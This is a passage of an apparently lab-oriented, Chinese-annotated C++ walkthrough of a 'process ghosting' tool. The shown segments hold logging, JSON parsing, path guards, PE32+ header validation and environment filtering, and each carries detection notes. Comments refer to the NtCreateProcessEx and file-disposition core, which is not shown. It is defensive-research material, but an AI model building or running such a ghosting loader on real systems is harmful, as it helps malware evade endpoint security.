    std::string out; out.reserve(s.size() + 8);  // 预留扩容空间，减少逐字节追加的重分配
    for (unsigned char c : s) {  // 按无符号字节遍历，避免高位字节出现负号
        if (c == '"' || c == '\\') { out.push_back('\\'); out.push_back((char)c); }  // 引号与反斜杠前补反斜杠
        else if (c < 0x20) { out += "\\u00"; out.push_back(hex[c >> 4]); out.push_back(hex[c & 0xF]); }  // 其余 <0x20 控制字符统一转义为 \u00xx
        else out.push_back((char)c); // 合法 UTF-8 多字节原样输出  // 合法 UTF-8 多字节原样输出，避免破坏中文路径
    }
    if (out.size() > 256) out.resize(256); // msg 单行 ≤256 字符  // msg 单行 <=256 字符，防止日志超长
    return out;  // 返回转义并截断后的文本
}
// utcNowIsoMs：生成 RFC 3339 UTC 毫秒时间戳 YYYY-MM-DDTHH:MM:SS.mmmZ。输入系统精确 FILETIME，
// 以 1601-01-01 为纪元，减去 11644473600 秒换算到 Unix 纪元；固定 UTC，不受本地时区影响。
std::string utcNowIsoMs() {
    FILETIME ft; GetSystemTimePreciseAsFileTime(&ft);  // 取系统精确 FILETIME（100 ns 为单位）
    uint64_t ticks = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;  // 组合高/低 32 位为 64 位 ticks
    uint64_t sec = ticks / 10000000ULL - 11644473600ULL;  // 1 秒 = 10000000 ticks；减去 1601->1970 的秒差
    uint64_t ms = (ticks / 10000ULL) % 1000ULL;  // 取秒内毫秒余数
    time_t t = (time_t)sec; struct tm gmt; gmtime_s(&gmt, &t);  // 转为 time_t 并按 UTC 拆解日历字段
    char buf[40]; std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03lluZ",  // 年需 +1900、月需 +1；毫秒按三位补零
        gmt.tm_year + 1900, gmt.tm_mon + 1, gmt.tm_mday, gmt.tm_hour, gmt.tm_min, gmt.tm_sec,  // 填充年/月/日/时/分/秒
        (unsigned long long)ms);  // 毫秒按无符号长长整型输出
    return buf;  // 返回 RFC 3339 UTC 毫秒字符串
}
// logLine：按 D02 第 4 节向 stderr 输出一行 JSON Lines。输入 level/lv（级别名与数值）、event、
// rc（0..4）、msg、可选 err（非空才写）、bytes 与 durationMs（>=0 才写）；无返回值。
// 失败分支：lv < g_minLevel 时直接丢弃；stderr 写失败不改变程序退出码与流程。
void logLine(const char* level, int lv, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long durationMs = -1) {
    if (lv < g_minLevel) return;  // 级别过滤：低于 g_minLevel 的日志直接丢弃
    std::fprintf(stderr, "{\"ts\":\"%s\",\"level\":\"%s\",\"component\":\"ghost\","  // 固定字段 ts/level/component=ghost/event/session_id/task_id/rc/msg
        "\"event\":\"%s\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":%d,\"msg\":\"%s\"",  // session_id 与 task_id 固定空串；msg 已转义
        utcNowIsoMs().c_str(), level, event, rc, jsonEscape(msg).c_str());  // 时间戳取 UTC 毫秒，msg 转义后写入
    if (err) std::fprintf(stderr, ",\"err\":\"%s\"", jsonEscape(err).c_str());  // 可选 err：非空才追加并转义
    if (bytes >= 0) std::fprintf(stderr, ",\"bytes\":%lld", bytes);  // 可选 bytes：非负才追加，记录读写字节数
    if (durationMs >= 0) std::fprintf(stderr, ",\"duration_ms\":%lld", durationMs);  // 可选 duration_ms：非负才追加
    std::fprintf(stderr, "}\n");  // 结束 JSON 对象并补换行，保证单行一条
}
// LOG：级别常量到级别名的映射宏，避免每处调用重复写字符串；##__VA_ARGS__ 支持省略可选参数。
#define LOG(LV, EVT, RC, MSG, ...) logLine(#LV, LV##_LV, EVT, RC, MSG, ##__VA_ARGS__)  // 例：LOG(INFO, "file.created", 0, "...") 展开为级别名 INFO 与 INFO_LV
constexpr int DEBUG_LV = 0, INFO_LV = 1, WARN_LV = 2, ERROR_LV = 3;  // 与 g_minLevel 比较用的四个级别数值
```
条件：见卡头前提；本段另需 `stderr` 可写（重定向到文件时由调用方把文件放在仅当前用户可读写的隔离目录，测试后删除）。
检测/噪声：日志为本程序自产记录，不是系统遥测；重定向到文件时文件创建与写入由调用方 shell 触发，日志只含路径、PE 元信息、NTSTATUS、Win32 错误码、字节数与退出码，不写 PE 内容与凭据。

### 3. 严格 JSON 对象解析器

本段实现只依赖标准库的递归下降 JSON 解析器 `JsonParser` 与通用值类型 `JVal`，把配置文件文本解析为带类型的对象树，严格拒绝 BOM 之外的非法 UTF-8 转义、未转义控制字符、重复键、超 32 层嵌套与尾随内容，并支持 `\uXXXX` 代理对合并为 UTF-8。输入是已通过大小与 UTF-8 校验的配置文本，输出为 `JVal` 与布尔成功标志；`wmain` 只取 `payload_pe`/`log_level` 字符串字段，其余结构错误统一归 `E_JSON`（退出 3），字段类型不符归 `E_VERIFY`（退出 3）。

```cpp
// ProcessGhosting.cpp 第 3/10 段：严格 JSON 对象解析器
// ---- 严格 JSON 解析：拒绝 BOM、非 UTF-8、重复键、尾随内容；只取本卡字段 ----
// JVal：JSON 通用值节点，type 区分 Null/Bool/Number/String/Array/Object；
// 仅 String 使用 str，Array/Object 递归持有子节点，用于构建顶层对象字段表并做类型检查。
struct JVal {
    enum Type { Null, Bool, Number, String, Array, Object } type = Null;  // 枚举标记 JSON 值类型，供类型检查拒绝非字符串配置项
    std::string str;  // 仅 String 类型使用
    std::vector<JVal> arr;  // 数组子值
    std::map<std::string, JVal> obj;  // 对象键值对
};
// JsonParser：单遍递归下降解析器，保存输入文本引用与当前位置；不复制配置内容。
// 限制嵌套深度 <=32 层，重复键视为语法错误；parse 成功后调用方仍需检查顶层为 Object。
class JsonParser {
    const std::string& s_; size_t i_ = 0;  // 输入文本引用与当前解析下标
// ws：跳过 JSON 允许的四种空白（空格、制表、换行、回车）；不修改其他字符。
    void ws() { while (i_ < s_.size() && (s_[i_] == ' ' || s_[i_] == '\t' || s_[i_] == '\n' || s_[i_] == '\r')) ++i_; }  // 逐字符消费空白，不改变其他字符
// appendUtf8：把 \uXXXX 解码出的单个码点编码回 UTF-8。输入码点与输出串引用，无返回值；
// 按码点范围选 1/2/3/4 字节模板，调用方已保证码点在 0..0x10FFFF 且不在代理区。
    static void appendUtf8(std::string& out, uint32_t cp) {
        if (cp < 0x80) out.push_back((char)cp);  // 1 字节：0x00..0x7F 原样
        else if (cp < 0x800) { out.push_back((char)(0xC0 | (cp >> 6))); out.push_back((char)(0x80 | (cp & 0x3F))); }  // 2/3/4 字节模板：起始位 + 若干 0x80 续字节
        else if (cp < 0x10000) { out.push_back((char)(0xE0 | (cp >> 12))); out.push_back((char)(0x80 | ((cp >> 6) & 0x3F))); out.push_back((char)(0x80 | (cp & 0x3F))); }  // 3 字节：0xE0 起始位与两个续字节
        else { out.push_back((char)(0xF0 | (cp >> 18))); out.push_back((char)(0x80 | ((cp >> 12) & 0x3F))); out.push_back((char)(0x80 | ((cp >> 6) & 0x3F))); out.push_back((char)(0x80 | (cp & 0x3F))); }  // 4 字节：0xF0 起始位与三个续字节（补充平面）
    }
// hex4：从当前位置读取 4 位十六进制数字（大小写均可）。成功写入 v 并前移 4 位、返回 true；
// 剩余不足 4 位或遇非十六进制字符返回 false，位置可能已部分前移，由调用方按语法错误终止。
    bool hex4(uint32_t& v) {
        if (i_ + 4 > s_.size()) return false; v = 0;  // 剩余不足 4 位即失败
        for (int k = 0; k < 4; ++k) {  // 逐位处理 4 个十六进制字符
            char c = s_[i_++]; v <<= 4;  // 先左移 4 位；遇非法字符时位置可能已部分前移
            if (c >= '0' && c <= '9') v |= (uint32_t)(c - '0');  // 0-9 直接换算
            else if (c >= 'a' && c <= 'f') v |= (uint32_t)(c - 'a' + 10);  // a-f 换算为 10..15
            else if (c >= 'A' && c <= 'F') v |= (uint32_t)(c - 'A' + 10);  // A-F 换算为 10..15
            else return false;  // 非十六进制字符 -> 语法错误
        }
        return true;  // 4 位读取成功
    }
// str：解析 JSON 字符串并解码转义序列。输入位置应为双引号，解码结果写入 out；
// 返回 true 表示遇到闭合引号；未闭合、未转义控制字符、非法转义、孤立代理项或缺失低位代理返回 false。
// 支持 \uD800..\uDBFF 紧跟 \uDC00..\uDFFF 的代理对并合并为补充平面码点。
    bool str(std::string& out) {
        if (i_ >= s_.size() || s_[i_] != '"') return false; ++i_; out.clear();  // 起始必须是双引号；前移后清空输出缓冲
        while (i_ < s_.size()) {  // 逐字节扫描到闭合引号或文本耗尽
            unsigned char c = (unsigned char)s_[i_++];  // 取当前字节并前移
            if (c == '"') return true;  // 未转义双引号结束字符串
            if (c < 0x20) return false;  // RFC 8259 禁止未转义控制字符
            if (c != '\\') { out.push_back((char)c); continue; }  // 普通字节（含 UTF-8 多字节序列）原样写入
            if (i_ >= s_.size()) return false;  // 反斜杠后无字符 -> 非法转义
            char e = s_[i_++];  // 取转义类型字符
            switch (e) {
            case '"': case '\\': case '/': out.push_back(e); break;  // 简单单字符转义：引号、反斜杠、斜杠
            case 'b': out.push_back('\b'); break; case 'f': out.push_back('\f'); break;  // b/f 转成退格与换页
            case 'n': out.push_back('\n'); break; case 'r': out.push_back('\r'); break;  // n/r 转成换行与回车
            case 't': out.push_back('\t'); break;  // t 转成制表符
            case 'u': {
                uint32_t cp = 0; if (!hex4(cp)) return false;  // 读取 \u 后的 4 位十六进制码元
                if (cp >= 0xD800 && cp <= 0xDBFF) { // 代理对：必须紧跟低位代理  // 高代理码元 0xD800..0xDBFF 必须紧跟低代理转义
                    if (i_ + 2 > s_.size() || s_[i_] != '\\' || s_[i_ + 1] != 'u') return false;  // 检查低位代理的 \u 前缀
                    i_ += 2; uint32_t lo = 0; if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;  // 跳过 \u 并校验低代理在 0xDC00..0xDFFF
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);  // 合并代理对为补充平面码点：0x10000 + ((高-0xD800)<<10) + (低-0xDC00)
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;  // 孤立低代理非法
                appendUtf8(out, cp); break;  // 把码点编码回 UTF-8 追加到输出
            }
            default: return false;  // 未知转义字符非法
            }
        }
        return false;  // 文本耗尽仍未遇到闭合引号
    }
// num：按 RFC 8259 数字词法校验一个数值并前移位置，不转换为 C++ 数值（配置字段均为字符串）。
// 返回 true 表示词法合法；缺整数位、前导 0 后跟数字、小数点或指数后缺数字均返回 false。
    bool num() {
        size_t start = i_;  // 记录起点用于判断是否消费了至少一个数字
        if (i_ < s_.size() && s_[i_] == '-') ++i_;  // 可选负号
        if (i_ >= s_.size() || !isdigit((unsigned char)s_[i_])) return false;  // 负号后必须有十进制数字
        if (s_[i_] == '0') ++i_; else while (i_ < s_.size() && isdigit((unsigned char)s_[i_])) ++i_;  // 禁止前导 0 后跟数字；非零整数连续读数字
        if (i_ < s_.size() && s_[i_] == '.') { ++i_; if (i_ >= s_.size() || !isdigit((unsigned char)s_[i_])) return false; while (i_ < s_.size() && isdigit((unsigned char)s_[i_])) ++i_; }  // 可选小数部分：小数点后至少一位数字
        if (i_ < s_.size() && (s_[i_] == 'e' || s_[i_] == 'E')) { ++i_; if (i_ < s_.size() && (s_[i_] == '+' || s_[i_] == '-')) ++i_; if (i_ >= s_.size() || !isdigit((unsigned char)s_[i_])) return false; while (i_ < s_.size() && isdigit((unsigned char)s_[i_])) ++i_; }  // 可选指数部分：e/E 后可选符号且至少一位数字
        return i_ > start;  // 返回是否实际消费了数字字符
    }
// lit：在当前位置匹配固定字面量（true/false/null），匹配成功则前移其长度并返回 true。
    bool lit(const char* t) { size_t n = std::strlen(t); if (s_.compare(i_, n, t) != 0) return false; i_ += n; return true; }  // 长度定长匹配，避免前缀误判（如 trueX）
// value：递归解析并校验一个 JSON 值，结果写入 out。输入深度计数用于限制嵌套不超过 32 层；
// 对象/数组构造子树且以 emplace 拒绝重复键，字符串解码存入 str，字面量按类型标记，数字只做词法校验。
// 返回 false 表示语法错误或超深，由 parse 归 E_JSON。
    bool value(JVal& out, int depth) {
        if (depth > 32) return false; ws(); if (i_ >= s_.size()) return false;  // 深度 >32 拒绝；跳过空白后检查文本是否耗尽
        char c = s_[i_];  // 按首字符分派到对象/数组/字符串/字面量/数字
        if (c == '{') {  // 对象值：递归解析成员，emplace 拒绝重复键
            ++i_; out.type = JVal::Object; ws();  // 消费左花括号并标记类型
            if (i_ < s_.size() && s_[i_] == '}') { ++i_; return true; }  // 空对象 {} 直接闭合
            while (true) {
                ws(); std::string key; if (!str(key)) return false; ws();  // 对象键必须是字符串，其后必须是冒号
                if (i_ >= s_.size() || s_[i_] != ':') return false; ++i_;  // 键后缺少冒号即语法错误
                JVal v; if (!value(v, depth + 1)) return false;  // 递归解析字段值，深度 +1
                if (!out.obj.emplace(key, std::move(v)).second) return false; // 重复键 → E_JSON  // 重复键 -> E_JSON，利用 map::emplace 的返回值判定
                ws(); if (i_ >= s_.size()) return false;  // 值后必须跟逗号或右花括号
                if (s_[i_] == ',') { ++i_; continue; }  // 逗号后继续读取下一个成员
                if (s_[i_] == '}') { ++i_; return true; }  // 右花括号闭合对象
                return false;
            }
        }
        if (c == '[') {  // 数组值：递归解析元素
            ++i_; out.type = JVal::Array; ws();  // 消费左方括号并标记类型
            if (i_ < s_.size() && s_[i_] == ']') { ++i_; return true; }  // 空数组 [] 直接闭合
            while (true) {
                JVal v; if (!value(v, depth + 1)) return false; out.arr.push_back(std::move(v));  // 递归解析元素并追加，深度 +1
                ws(); if (i_ >= s_.size()) return false;  // 元素后必须跟逗号或右方括号
                if (s_[i_] == ',') { ++i_; continue; }  // 逗号后继续读取下一个元素
                if (s_[i_] == ']') { ++i_; return true; }  // 右方括号闭合数组
                return false;
            }
        }
        if (c == '"') { out.type = JVal::String; return str(out.str); }  // 字符串值：解码后存入 str
        if (c == 't') { if (!lit("true")) return false; out.type = JVal::Bool; return true; }  // true 字面量
        if (c == 'f') { if (!lit("false")) return false; out.type = JVal::Bool; return true; }  // false 字面量
        if (c == 'n') { if (!lit("null")) return false; out.type = JVal::Null; return true; }  // null 字面量
        out.type = JVal::Number; return num();  // 其余首字符按数字词法校验
    }
public:
// 构造函数：保存待解析文本引用，不复制内容；调用期间 text 必须保持有效。
    explicit JsonParser(const std::string& s) : s_(s) {}
// parse：解析入口，调用 value(out, 0) 后跳过尾随空白并要求恰好消费全部输入。
// 返回 true 表示文档语法合法；顶层值类型与字段语义由 wmain 进一步检查。
    bool parse(JVal& out) { if (!value(out, 0)) return false; ws(); return i_ == s_.size(); }  // value(out,0) 后再跳过空白，要求到达文本末尾（无尾随内容）
};
```
条件：见卡头前提；本段另需输入文本已由 `wmain` 限制在 1 MiB 内且无 UTF-8 BOM。
检测/噪声：无独立行为，随主流程（配置合并与路径护栏）触发；纯内存解析不产生文件、进程或网络事件。

### 4. 配置结构、路径护栏与文件读取

本段定义合并后的运行选项 `Config`，提供 `startsWithI` 不区分大小写前缀比较、`pathGuard` 路径规范化与系统目录/Program Files 护栏，以及 `parseLevel` 日志级别映射和 `fileToBytes` 的 1 B–64 MiB 一次性读取。输入为 UTF-8 路径或原始字节路径，输出规范化 UTF-16 路径、PE 字节缓冲、`rc` 与 `err`；路径含 `..`/UNC、超 260 字符、命中系统目录或文件不可读/空/超限时分别归 `E_ARG`（1）、`E_NOT_FOUND`（1）或 `E_VERIFY`（3），不创建临时文件或进程。

```cpp
// ProcessGhosting.cpp 第 4/10 段：配置结构、路径护栏与文件读取
// ---- 配置合并（命令行 > 环境变量 > JSON > 编译宏）与路径护栏 ----
// Config：四层配置合并后的运行选项。payload/configPath 为 UTF-16 路径；logLevel 为过滤阈值；
// payloadExplicit/configExplicit 标记显式来源（决定是否满足正式运行要求与显式配置缺失是否报错）；
// dispositionEx 取 0 表示经典 FileDispositionInformation，1 表示 FileDispositionInformationEx。
struct Config {
    std::wstring payload, configPath;  // payload/configPath 为 UTF-16 路径；waitMs 单位毫秒
    int logLevel = 1; DWORD waitMs = 5000;  // 显式来源标记与 --disposition 分支选择
    bool selftest = false, payloadExplicit = false, configExplicit = false;
    int dispositionEx = 0; // 0=FileDispositionInformation, 1=FileDispositionInformationEx
};
// startsWithI：不区分大小写判断 s 是否以 p 开头。输入两个宽字符串，返回布尔值；
// 由 pathGuard 用于系统目录与 Program Files 护栏比较，无失败分支。
bool startsWithI(const std::wstring& s, const std::wstring& p) {
    return s.size() >= p.size() && _wcsnicmp(s.c_str(), p.c_str(), p.size()) == 0;  // 长度足够且前 p.size() 个字符不区分大小写相同
}
// pathGuard：校验并规范化路径，输出 full 与错误文本 err，返回 bool。
// 拒绝空串、>260 字符、含 ".." 遍历、UNC/设备路径（\\ 前缀）与 GetFullPathNameW 失败；
// 再拒绝规范化路径落在 Windows 目录、System32、Program Files 或 Program Files(x86) 之下，
// 确保只操作自备测试文件；失败时 err 以 E_ARG 开头，由 wmain 写 fatal 并退出 1。
bool pathGuard(const std::wstring& raw, std::wstring& full, std::string& err) {
    if (raw.empty() || raw.size() > 260 || raw.find(L"..") != std::wstring::npos) { err = "E_ARG: path length or traversal"; return false; }  // 长度、目录穿越与 UNC/设备路径一律拒绝
    if (raw.size() >= 2 && raw[0] == L'\\' && raw[1] == L'\\') { err = "E_ARG: UNC/device path rejected"; return false; }  // 反斜杠开头 UNC/设备路径不是本卡允许的自备文件路径
    wchar_t buf[MAX_PATH * 2]; DWORD n = GetFullPathNameW(raw.c_str(), MAX_PATH * 2, buf, nullptr);  // 用 MAX_PATH*2 缓冲规范化为绝对路径，避免相对路径绕过前缀比较
    if (n == 0 || n >= MAX_PATH * 2) { err = "E_ARG: GetFullPathNameW failed"; return false; }  // 返回 0 或缓冲不足视为失败
    full.assign(buf, n);  // 保存实际写入长度（不含 NUL）
    wchar_t sysDir[MAX_PATH], winDir[MAX_PATH], pf[MAX_PATH], pf86[MAX_PATH];  // 四个受保护目录的定长缓冲
    GetSystemDirectoryW(sysDir, MAX_PATH); GetWindowsDirectoryW(winDir, MAX_PATH);  // 取 Windows 目录与 System32 目录
    GetEnvironmentVariableW(L"ProgramFiles", pf, MAX_PATH); GetEnvironmentVariableW(L"ProgramFiles(x86)", pf86, MAX_PATH);  // 取 32/64 位 Program Files 环境变量
    if (startsWithI(full, sysDir) || startsWithI(full, winDir) ||  // 不区分大小写前缀比较命中受保护目录
        (pf[0] && startsWithI(full, pf)) || (pf86[0] && startsWithI(full, pf86))) {  // 仅当环境变量非空时才参与比较
        err = "E_ARG: path under system or Program Files"; return false; // 禁止触碰系统目录  // 禁止触碰系统目录，err 以 E_ARG 开头
    }
    return true;  // 通过护栏，full 为规范化绝对路径
}
// parseLevel：把日志级别名映射为 0..3（DEBUG/INFO/WARN/ERROR）。输入字符串，返回 -1 表示非法级别。
int parseLevel(const std::string& s) {
    if (s == "DEBUG") return 0; if (s == "INFO") return 1;  // 四个合法级别名；其他字符串返回 -1
    if (s == "WARN") return 2; if (s == "ERROR") return 3; return -1;  // 非法级别由 wmain 归 E_ARG(1)
}
// fileToBytes：把 <PAYLOAD_PE> 全部字节读入 out。输入规范化路径与上限 cap（64 MiB），
// 输出字节向量、退出码 rc 与错误文本 err；返回 true 表示读取完整。
// 失败分支：打不开或空文件归 rc=1（E_NOT_FOUND: cannot open/empty payload），超 cap 归 rc=3
//（E_VERIFY: payload over 64 MiB），短读归 rc=1（E_NOT_FOUND: short read），绝不返回部分内容。
bool fileToBytes(const std::wstring& path, size_t cap, std::vector<uint8_t>& out, int& rc, std::string& err) {
    std::ifstream f(path, std::ios::binary | std::ios::ate);  // 二进制 + ate 模式打开，便于 tellg 取文件大小
    if (!f) { rc = 1; err = "E_NOT_FOUND: cannot open payload"; return false; }  // 打不开归 E_NOT_FOUND(1)
    std::streamoff sz = f.tellg();  // 取文件长度（单位字节）
    if (sz <= 0 || (uint64_t)sz > cap) { rc = (sz <= 0) ? 1 : 3; err = (sz <= 0) ? "E_NOT_FOUND: empty payload" : "E_VERIFY: payload over 64 MiB"; return false; }  // 空文件归 1，超过 64 MiB 归 3（E_VERIFY）
    f.seekg(0, std::ios::beg);  // 回到文件起点准备读取
    out.assign((size_t)sz, 0);  // 按长度分配输出缓冲并清零
    if (!f.read((char*)out.data(), sz)) { rc = 1; err = "E_NOT_FOUND: short read"; return false; }  // 一次读满；读失败或短读归 E_NOT_FOUND(1)
    return true;  // 读取完整，out 含全部 PE 字节
}
```
条件：见卡头前提；本段另需进程可读取自备测试 PE，且路径来自命令行、环境变量、JSON 或编译期默认宏之一。
检测/噪声：读取自备测试 PE 属于本地文件访问，可被文件审计或 EDR 文件读取遥测记录；路径护栏为纯内存比较，不产生事件。

### 5. PE32+ 头解析与安全校验

本段提供 `rd16`/`rd32`/`rd64`/`alignUp` 小端读取与对齐辅助，并实现 `validatePe`：按 DOS/NT 头、COFF 头、PE32+ 可选头、数据目录、节表的顺序校验 AMD64 非 DLL 可执行文件、对齐与 `SizeOfImage` 边界、入口 RVA、节表范围，并强制导入/延迟导入/CLR/TLS 四个目录为空。输入为只读文件字节缓冲，输出 `PeInfo` 与失败原因；因 `NtCreateProcessEx` 不运行加载器，任一结构性不符都返回 `false`，由调用方归 `E_VERIFY`（退出 3）。

```cpp
// ProcessGhosting.cpp 第 5/10 段：PE32+ 头解析与安全校验
// ---- PE 头校验：PE32+/AMD64 可执行文件、无外部导入/TLS/CLR ----
// PeInfo：从 PE32+ 读出的只读元数据，供入口计算、日志与校验使用（入口 RVA、SizeOfImage、节数、首选基址）。
struct PeInfo { DWORD entryRva, sizeOfImage, sizeOfHeaders, numSections; uint64_t preferredBase; };
// rd16/rd32/rd64：按小端从原始字节缓冲读取 2/4/8 字节无符号整数，调用方已保证偏移在范围内。
static inline uint16_t rd16(const uint8_t* p) { return (uint16_t)(p[0] | (p[1] << 8)); }
static inline uint32_t rd32(const uint8_t* p) { return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) | ((uint32_t)p[3] << 24); }  // 低字节在前拼 2 字节
static inline uint64_t rd64(const uint8_t* p) { return (uint64_t)rd32(p) | ((uint64_t)rd32(p + 4) << 32); }  // 低 16 位在前拼 4 字节
// alignUp：把 v 按节对齐 a 向上取整，用于节跨度与 SizeOfImage 边界校验；a 为 2 的幂且非零。
static inline uint32_t alignUp(uint32_t v, uint32_t a) { return (v + a - 1) & ~(a - 1); }  // 低 32 位在前拼 8 字节（ImageBase/首选基址）
// validatePe：解析并校验自备 PE32+/AMD64 非 DLL 测试文件头，只读输入缓冲、不执行也不修改。
// 输入字节向量 b，输出 PeInfo 与 err；返回 true 表示全部结构与安全约束通过，false 时 err 以 E_VERIFY 开头。
// 校验顺序：DOS MZ -> e_lfanew/PE 签名 -> COFF（AMD64/可执行/非 DLL）-> 可选头（PE32+ 与字段边界）
// -> 数据目录（导入/TLS/延迟导入/CLR 必须为空）-> 节表（数量、原始偏移与虚拟跨度不越界）。
bool validatePe(const std::vector<uint8_t>& b, PeInfo& info, std::string& err) {
    const uint8_t* p = b.data(); size_t n = b.size();  // 捕获字节缓冲指针与长度，减少重复索引
    if (n < 0x40 || p[0] != 'M' || p[1] != 'Z') { err = "E_VERIFY: missing MZ"; return false; }  // DOS 头至少 0x40 字节且前两字节为 MZ
    uint32_t lfa = rd32(p + 0x3C); // e_lfanew  // e_lfanew 位于 DOS 头 +0x3C
    if (lfa > n - 0x18 || lfa < 0x40 || std::memcmp(p + lfa, "PE\0\0", 4) != 0) { err = "E_VERIFY: bad PE signature"; return false; }  // 拒绝 e_lfanew 落在 DOS 头内、越过 NT 签名或越界，并核对 "PE\0\0"
    const uint8_t* coff = p + lfa + 4;  // COFF 头从 PE 签名后 4 字节开始
    info.numSections = rd16(coff + 2);  // NumberOfSections 位于 COFF +2
    uint16_t optSize = rd16(coff + 16), chars = rd16(coff + 18);  // SizeOfOptionalHeader (+16) 与 Characteristics (+18)
    if (rd16(coff) != IMAGE_FILE_MACHINE_AMD64 || !(chars & IMAGE_FILE_EXECUTABLE_IMAGE) || (chars & IMAGE_FILE_DLL)) {  // Machine 必须 AMD64、必须可执行且不得为 DLL
        err = "E_VERIFY: require AMD64 EXE"; return false;  // 非 AMD64 PE32+ 可执行文件一律拒绝
    }
    if (optSize < 0x70 || (size_t)lfa + 24 + optSize > n) { err = "E_VERIFY: optional header truncated"; return false; }  // 可选头至少 0x70 字节且完整落在文件内
    const uint8_t* opt = coff + 20;  // 可选头起点 = COFF + 20
    if (rd16(opt) != IMAGE_NT_OPTIONAL_HDR64_MAGIC) { err = "E_VERIFY: require PE32+"; return false; }  // Magic 必须为 0x20B（PE32+）
    info.entryRva = rd32(opt + 0x10);  // AddressOfEntryPoint 位于可选头 +0x10
    info.preferredBase = rd64(opt + 0x18);  // ImageBase 位于可选头 +0x18
    uint32_t secAlign = rd32(opt + 0x20), fileAlign = rd32(opt + 0x24);  // SectionAlignment/FileAlignment 位于 +0x20/+0x24
    info.sizeOfImage = rd32(opt + 0x38); info.sizeOfHeaders = rd32(opt + 0x3C);  // SizeOfImage/SizeOfHeaders 位于 +0x38/+0x3C
    uint32_t nrva = rd32(opt + 0x6C);  // NumberOfRvaAndSizes 位于 +0x6C
    if (secAlign < 0x1000 || (secAlign & (secAlign - 1)) || fileAlign < 0x200 ||  // 对齐须为合法 2 的幂且不小于页/文件最小粒度
        info.sizeOfImage < 0x1000 || info.sizeOfImage > (64u << 20) || (info.sizeOfImage % secAlign) ||  // SizeOfImage 限 0x1000..64 MiB 且按节对齐
        info.sizeOfHeaders < 0x40 || info.sizeOfHeaders > n || info.entryRva == 0 || info.entryRva >= info.sizeOfImage ||  // SizeOfHeaders 必须落在文件内，入口 RVA 非零且在映像内
        info.preferredBase < 0x10000 || info.preferredBase > 0x00007FFFFFFF0000ULL) {  // 首选基址须落在用户态合法范围（避免内核地址）
        err = "E_VERIFY: invalid optional header fields"; return false;  // 任一可选头字段不合理即按 E_VERIFY 拒绝
    }
    // 目录索引：1=IMPORT、9=TLS、13=DELAY_IMPORT、14=COM_DESCRIPTOR；NtCreateProcessEx 不运行加载器
    const uint8_t* dd = opt + 0x70;  // DataDirectory 起点 = 可选头 +0x70
    for (uint32_t idx : {1u, 9u, 13u, 14u}) {  // 目录索引：1=IMPORT、9=TLS、13=DELAY_IMPORT、14=COM_DESCRIPTOR；NtCreateProcessEx 不运行加载器
        if (idx < nrva && (size_t)(dd + idx * 8 + 8) <= opt + optSize &&  // 检查项在 NumberOfRvaAndSizes 内且不越过可选头
            (rd32(dd + idx * 8) || rd32(dd + idx * 8 + 4))) {  // RVA 或 Size 任一非零即要求无外部导入
            err = "E_VERIFY: import/TLS/CLR directory must be empty"; return false;  // 导入/TLS/CLR/延迟导入目录必须为空
        }
    }
    if (info.numSections == 0 || info.numSections > 96 ||  // 节数 1..96 且节表整体不越过文件末尾
        (size_t)lfa + 24 + optSize + info.numSections * 40 > n) { err = "E_VERIFY: section table out of bounds"; return false; }  // 节表越界返回 E_VERIFY
    const uint8_t* sec = opt + optSize;  // 节表紧随可选头，每项 40 字节
    for (uint16_t i = 0; i < info.numSections; ++i) {  // 逐节校验虚拟跨度与原始文件范围
        const uint8_t* sh = sec + i * 40;  // 当前节头地址 = 节表起点 + i*40
        uint32_t vsize = rd32(sh + 8), va = rd32(sh + 12), rawSize = rd32(sh + 16), rawPtr = rd32(sh + 20);  // VirtualSize/VA/SizeOfRawData/PointerToRawData 位于节头 +8/+12/+16/+20
        if (vsize > (64u << 20) || va % secAlign || rawSize > 0 && (uint64_t)rawPtr + rawSize > n ||  // 原始范围不得越过文件末尾，虚拟跨度按节对齐后不得越过 SizeOfImage
            (uint64_t)va + alignUp(std::max(vsize, rawSize), secAlign) > info.sizeOfImage) {  // alignUp 保证与内存管理器按页映射的跨度一致
            err = "E_VERIFY: section range invalid"; return false;  // 任一节范围非法即拒绝
        }
    }
    return true;  // 全部校验通过，返回 PeInfo
}
```
条件：见卡头前提；本段为纯内存解析，要求 `<PAYLOAD_PE>` 是操作者自备的无外部导入 AMD64 PE32+ 最小测试文件。
检测/噪声：无独立行为，随主流程（主流程 runGhost 与离线自检）触发；只读本地字节，不执行 PE 代码，不产生系统遥测事件。

### 6. 环境块过滤与 UNICODE_STRING 构造

本段负责子进程环境隔离与进程参数辅助：`buildCleanEnvironment` 从 `GetEnvironmentStringsW` 复制环境串并剔除 `CSKF_*` 前缀，避免靶场注入值进入子进程；`measureEnvBlock` 在 1 MiB 上限内测量双 NUL 结尾的环境块字节数；`makeUs` 把宽字符串包装为 `UNICODE_STRING`。输出为过滤后的宽字符缓冲、环境块长度与初始化后的 `UNICODE_STRING`；环境源为空或双 NUL 缺失时返回空结果，由 `setupParams` 归 `E_VERIFY` 拒绝。

```cpp
// ProcessGhosting.cpp 第 6/10 段：环境块过滤与 UNICODE_STRING 构造
// ---- 环境块与进程参数：过滤 CSKF_*，按原地址复制归一化参数 ----
// buildCleanEnvironment：复制本进程环境块并剔除 CSKF_* 变量，避免靶场注入值进入子进程。
// 无输入，返回以双 NUL 结尾的宽字符向量；GetEnvironmentStringsW 失败时返回空向量，由 setupParams 处理。
// 环境变量中的 CSKF_* 前缀由 D02 注入，自备测试子进程不应继承这些靶场值。
std::vector<wchar_t> buildCleanEnvironment() {
    const wchar_t* src = GetEnvironmentStringsW();  // 取本进程环境块起始指针；失败返回空向量
    std::vector<wchar_t> out;  // 输出宽字符向量
    if (!src) return out;  // 环境块不可用时返回空，由 setupParams 判错
    for (const wchar_t* e = src; *e; ) {  // 以双 NUL 中的首个 NUL 为单条环境变量结尾
        bool sensitive = _wcsnicmp(e, L"CSKF_", 5) == 0; // 不把 D02 注入值带入子进程  // 判定是否以 CSKF_ 开头（不区分大小写），命中则整条丢弃
        if (!sensitive) {  // 仅复制非敏感环境变量，避免 D02 注入值进入子进程
